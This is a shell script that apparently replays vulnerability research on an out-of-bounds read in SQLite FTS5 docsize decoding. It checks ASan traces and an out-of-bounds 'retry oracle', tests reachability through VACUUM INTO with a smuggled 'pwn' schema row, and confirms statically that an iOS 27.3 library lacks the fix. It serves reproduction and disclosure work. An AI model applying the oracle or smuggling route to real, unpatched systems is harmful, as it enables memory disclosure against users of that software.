#!/bin/sh
# docsize-2712 (wave 26) - replay of the key results.  Lab Linux x86_64 + static
# iOS 27.3 only; no device test (COM.md d367d03).  Exit 0 = all checks passed.
#
#   A. forum PoC (bug 251a6ce62e): 3.53/3.54/3.55 ASan READ of size 1 in
#      sqlite3Fts5GetVarint32 <- fts5StorageDecodeSizeArray <- sqlite3Fts5StorageDocsize
#      <- fts5ApiColumnSize <- fts5Bm25Function; non-ASan -> "malformed"
#   B. xColumnSize() retry oracle (custom aux function, fts5_api xCreateFunction):
#      unfixed 3.55: first call 267 (SQLITE_CORRUPT_VTAB), second call rc=0 with the
#      count derived from the out-of-bounds bytes; fixed 3.55: both calls 267.
#   C. guard-allocator matrix (tools/replay_matrix.py): observed count == varint
#      model for 1..5 in-record bytes; up to 8 bytes read past the record (9-byte varint)
#   D. lookaside threshold: record <= 1200 bytes comes from a lookaside slot (the
#      byte after is not the allocator pad); >= 1201 from sqlite3_malloc (pad seen)
#   E. built-ins: snippet() also reads OOB (same stack), highlight() does not;
#      non-ASan: bm25/snippet -> "database disk image is malformed", no output
#   F. reachability: VACUUM main INTO on a READONLY connection with a smuggled
#      schema row  CREATE TABLE IF NOT EXISTS pwn AS SELECT bm25(t) FROM main.t('abc')
#      -> same READ in sqlite3RunVacuum..execSql (3.53/3.55 ASan); non-ASan rc=11
#      forged-trigger route: refused ("cannot reference objects in database main")
#   G. static 27.3: fix 7386ba0af6949 ABSENT (tools/check_apple_docsize.py)
set -e
HERE=$(cd "$(dirname "$0")" && pwd)
W=${WORK:-/tmp/docsize-2712}
B=$W/bin
WD=$W/work
PY=${PY:-/tmp/nb-ios-venv/bin/python}
LIB=${LIBSQLITE:-/tmp/nb/ios/libsqlite3.dylib}
AW="detect_leaks=0"
mkdir -p "$WD" "$HERE/logs"
for b in sqlite3_355_asan sqlite3_355 sqlite3_353_asan sqlite3_354_asan \
         oracle_355 oracle_353 oracle_354 oracle_355_fix sqlite3_355_fix \
         sqlite3_355_fix_asan sim_355_asan; do
  [ -x "$B/$b" ] || { echo "missing $B/$b (run build.sh and build_fix.sh)"; exit 2; }
done
cd "$WD"

echo "== A. forum PoC (docsize.py), bm25(t)"
for v in 353 354 355; do
  rm -f "doc$v.db"
  python3 "$HERE/pocs/docsize.py" | "$B/sqlite3_355" -bail "doc$v.db" > "$HERE/logs/build_doc$v.txt" 2>&1
  set +e
  ASAN_OPTIONS=$AW "$B/sqlite3_${v}_asan" --safe -readonly "doc$v.db" "SELECT bm25(t) FROM t('abc');" > "$HERE/logs/forum_${v}_asan.txt" 2>&1
  rc=$?
  set -e
  grep -q "READ of size 1" "$HERE/logs/forum_${v}_asan.txt"
  grep -q "fts5StorageDecodeSizeArray" "$HERE/logs/forum_${v}_asan.txt"
  grep -q "fts5Bm25Function" "$HERE/logs/forum_${v}_asan.txt"
  grep -q "0 bytes after 1216-byte region" "$HERE/logs/forum_${v}_asan.txt"
  echo "   $v ASan rc=$rc: READ 1 after 1216-byte region, bm25 OK"
done
set +e
"$B/sqlite3_355" --safe -readonly doc355.db "SELECT bm25(t) FROM t('abc');" > "$HERE/logs/forum_355_nonasan.txt" 2>&1
set -e
grep -q "database disk image is malformed" "$HERE/logs/forum_355_nonasan.txt"
echo "   3.55 non-ASan: bm25 -> database disk image is malformed OK"

echo "== B. xColumnSize() retry oracle (fts5_api xCreateFunction)"
"$B/oracle_355" retry doc355.db 134 > "$HERE/logs/oracle_retry_355.txt" 2>&1
grep -q "rc1=267 n1=[0-9][0-9]* | rc2=0 n2=" "$HERE/logs/oracle_retry_355.txt"
n1=$(grep -o "n1=[0-9]*" "$HERE/logs/oracle_retry_355.txt" | head -1 | cut -d= -f2)
n2=$(grep -o "n2=[0-9]*" "$HERE/logs/oracle_retry_355.txt" | head -1 | cut -d= -f2)
[ "$n1" = "$n2" ]
echo "   unfixed 3.55: rc1=267, rc2=0, n1=n2=$n1 (cached count from the OOB bytes) OK"
"$B/oracle_355_fix" retry doc355.db 134 > "$HERE/logs/oracle_retry_355_fix.txt" 2>&1
grep -q "rc1=267 n1=0 | rc2=267 n2=0" "$HERE/logs/oracle_retry_355_fix.txt"
echo "   fixed 3.55: rc1=267 rc2=267 (flag kept, no cached count) OK"

echo "== C. guard-allocator matrix (records with 1, 2, 5 in-record varint bytes)"
python3 "$HERE/tools/replay_matrix.py" "$B" "$WD" "$HERE" > "$HERE/logs/guard_matrix.txt" 2>&1
tail -1 "$HERE/logs/guard_matrix.txt"
grep -q "0 mismatches" "$HERE/logs/guard_matrix.txt"
grep -q "pad=128: observed n1=n2=128 model value=128 (varint len=9, OOB bytes read=8) OK" "$HERE/logs/guard_matrix.txt"
grep -q "pad=255: observed n1=n2=2147483647" "$HERE/logs/guard_matrix.txt"

echo "== D. lookaside threshold (record 1200 vs 1201 bytes, guard pad 65)"
for N in 1200 1201; do
  rec=$(python3 "$HERE/pocs/mkrec.py" $N)
  rm -f "m$N.db"
  python3 "$HERE/pocs/mkdb.py" "m$N.db" "$rec" | "$B/sqlite3_355" -bail "m$N.db" >/dev/null 2>&1
  "$B/oracle_355" guard 65 retry "m$N.db" 134 > "$HERE/logs/guard_N$N.txt" 2>&1
done
grep -q "n1=65" "$HERE/logs/guard_N1201.txt"
! grep -q "n1=65" "$HERE/logs/guard_N1200.txt"
echo "   N=1200 (lookaside): pad not seen; N=1201 (sqlite3_malloc): pad=65 seen OK"

echo "== E. built-ins"
set +e
ASAN_OPTIONS=$AW "$B/sqlite3_355_asan" --safe -readonly doc355.db "SELECT snippet(t,-1,'[',']','...',64) FROM t('abc');" > "$HERE/logs/snippet_355_asan.txt" 2>&1
set -e
grep -q "READ of size 1" "$HERE/logs/snippet_355_asan.txt"
grep -q "fts5SnippetFunction" "$HERE/logs/snippet_355_asan.txt"
"$B/sqlite3_355" --safe -readonly doc355.db "SELECT snippet(t,-1,'[',']','...',64) FROM t('abc');" > "$HERE/logs/snippet_355_nonasan.txt" 2>&1 || true
grep -q "database disk image is malformed" "$HERE/logs/snippet_355_nonasan.txt"
"$B/sqlite3_355" --safe -readonly doc355.db "SELECT quote(highlight(t,0,'[',']')) FROM t('abc');" > "$HERE/logs/highlight_355_nonasan.txt" 2>&1
grep -q "'\[abc\]'" "$HERE/logs/highlight_355_nonasan.txt"
set +e
ASAN_OPTIONS=$AW "$B/sqlite3_355_asan" --safe -readonly doc355.db "SELECT quote(highlight(t,0,'[',']')) FROM t('abc');" > "$HERE/logs/highlight_355_asan.txt" 2>&1
set -e
grep -q "'\[abc\]'" "$HERE/logs/highlight_355_asan.txt"
! grep -q "READ of size" "$HERE/logs/highlight_355_asan.txt"
echo "   snippet: READ 1 (ASan) / malformed (non-ASan); highlight: no docsize read OK"

echo "== F. reachability through VACUUM main INTO (READONLY fresh connection)"
rm -f out_plain.db
"$B/oracle_355" vac doc355.db out_plain.db > "$HERE/logs/plain_vac_355.txt" 2>&1
grep -q "rc=0" "$HERE/logs/plain_vac_355.txt"
"$B/oracle_355" query out_plain.db "SELECT count(*) FROM sqlite_schema" > "$HERE/logs/plain_vac_out.txt" 2>&1
cp doc355.db smug355.db
"$B/sqlite3_355" -bail smug355.db < "$HERE/pocs/build_smug.sql" > "$HERE/logs/build_smug.txt" 2>&1
rm -f out_smug.db
set +e
ASAN_OPTIONS=$AW "$B/sim_355_asan" run smug355.db out_smug.db > "$HERE/logs/smug_vac_355_asan.txt" 2>&1
set -e
grep -q "READ of size 1" "$HERE/logs/smug_vac_355_asan.txt"
grep -q "fts5Bm25Function" "$HERE/logs/smug_vac_355_asan.txt"
grep -q "sqlite3RunVacuum" "$HERE/logs/smug_vac_355_asan.txt"
rm -f out_smug.db
"$B/oracle_355" vac smug355.db out_smug.db > "$HERE/logs/smug_vac_355_nonasan.txt" 2>&1 || true
grep -q "rc=11" "$HERE/logs/smug_vac_355_nonasan.txt"
echo "   VACUUM smuggled SELECT bm25: READ 1 in sqlite3RunVacuum (ASan), rc=11 (non-ASan) OK"
cp doc355.db trig355.db
"$B/sqlite3_355" -bail trig355.db < "$HERE/pocs/build_trig.sql" > "$HERE/logs/build_trig.txt" 2>&1
rm -f out_trig.db
ASAN_OPTIONS=$AW "$B/sim_355_asan" run trig355.db out_trig.db > "$HERE/logs/trig_vac_355_asan.txt" 2>&1 || true
grep -q "cannot reference objects in database main" "$HERE/logs/trig_vac_355_asan.txt"
! grep -q "READ of size" "$HERE/logs/trig_vac_355_asan.txt"
echo "   forged-trigger route: refused (cannot reference objects in database main) OK"

echo "== G. fix control and static check"
"$B/sqlite3_355_fix" --safe -readonly doc355.db "SELECT bm25(t) FROM t('abc');" > "$HERE/logs/fix_355_nonasan.txt" 2>&1 || true
grep -q "database disk image is malformed" "$HERE/logs/fix_355_nonasan.txt"
set +e
ASAN_OPTIONS=$AW "$B/sqlite3_355_fix_asan" --safe -readonly doc355.db "SELECT bm25(t) FROM t('abc');" > "$HERE/logs/fix_355_asan.txt" 2>&1
set -e
! grep -q "READ of size" "$HERE/logs/fix_355_asan.txt"
grep -q "malformed" "$HERE/logs/fix_355_asan.txt"
"$B/oracle_355_fix" guard 65 retry doc355.db 134 > "$HERE/logs/guard_fix_65.txt" 2>&1
grep -q "rc1=267 n1=0 | rc2=267 n2=0" "$HERE/logs/guard_fix_65.txt"
echo "   fixed 3.55: ASan clean, guard pad not read (n=0) OK"
LIBSQLITE="$LIB" "$PY" "$HERE/tools/check_apple_docsize.py" > "$HERE/logs/apple_check_docsize.txt" 2>&1
grep -q "VERDICT: fix 7386ba0af6949 (docsize truncated-varint check) ABSENT in iOS 27.3 libsqlite3" "$HERE/logs/apple_check_docsize.txt"
grep -q "sqlite3Fts5StorageDocsize = 0x19e9090d8..0x19e909290" "$HERE/logs/apple_check_docsize.txt"
grep -q "sFts5Api table 0x1e41549c0: iVersion=4, xColumnSize = 0x19e906860" "$HERE/logs/apple_check_docsize.txt"
echo "   static 27.3: sqlite3Fts5StorageDocsize 0x19e9090d8, sFts5Api xColumnSize 0x19e906860, guard ABSENT OK"
echo "run_all OK"
